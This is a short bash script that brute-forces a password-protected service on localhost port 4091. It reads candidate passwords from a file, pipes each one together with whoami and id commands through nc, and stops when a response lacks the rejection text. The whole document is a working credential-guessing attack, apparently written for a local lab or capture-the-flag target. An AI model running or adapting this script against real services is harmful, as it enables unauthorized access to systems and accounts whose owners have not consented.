#!/bin/bash
# passwords.txt format: one password per line
while IFS= read -r secret; do
  echo "Trying: $secret"
  (echo -ne "$secret\n"; echo 'whoami'; echo 'id'; echo 'exit') | nc localhost 4091 2>/dev/null | grep -v "WRONG\|Password:"
  if [ $? -eq 0 ]; then
    echo "SUCCESS with: $secret"
    break
  fi
done < passwords.txt
